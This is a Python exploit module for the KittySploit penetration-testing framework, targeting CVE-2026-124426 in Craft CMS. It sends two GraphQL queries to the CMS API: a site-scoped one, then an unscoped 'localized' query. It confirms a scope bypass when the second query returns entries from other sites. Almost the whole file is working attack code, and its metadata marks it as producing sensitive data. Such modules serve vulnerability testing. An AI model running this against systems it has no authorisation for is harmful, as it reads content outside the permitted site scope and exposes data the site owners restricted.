#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-124426 — Craft CMS GraphQL localized field bypass."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Craft CMS CVE-2026-124426 GraphQL bypass proof",
        "description": (
            "Compares localized(siteId:2) vs localized { siteId } GraphQL "
            "responses for sites-scope bypass."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-124426"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-124426"],
        "tags": ["craftcms", "graphql", "cve-2026-124426", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/craftcms_cve_2026_124426_detect"],
            },
        },
    }

    site_id = OptInteger(2, "siteId in localized(siteId: N) probe", required=False)

    def _gql(self, query: str) -> str:
        r = self.http_request(
            "POST",
            "/actions/graphql/api",
            headers={"Content-Type": "application/json"},
            data=f'{{"query":"{query}"}}',
            allow_redirects=False,
        )
        return r.text or "" if r and int(r.status_code or 0) == 200 else ""

    def run(self):
        sid = int(self.site_id or 2)
        blocked = self._gql(f"{{ entries {{ localized(siteId: {sid}) {{ id }} }} }}")
        if '"localized":[]' not in blocked:
            print_error("Baseline scoped query did not return empty localized")
            return False
        bypass = self._gql("{ entries { localized { id siteId } } }")
        if '"localized":[{' not in bypass or '"siteId":' not in bypass:
            print_error("Bypass query did not return localized entries")
            return False
        print_success("Craft GraphQL sites-scope bypass confirmed")
        self.set_info(severity="high", cve="CVE-2026-124426")
        return True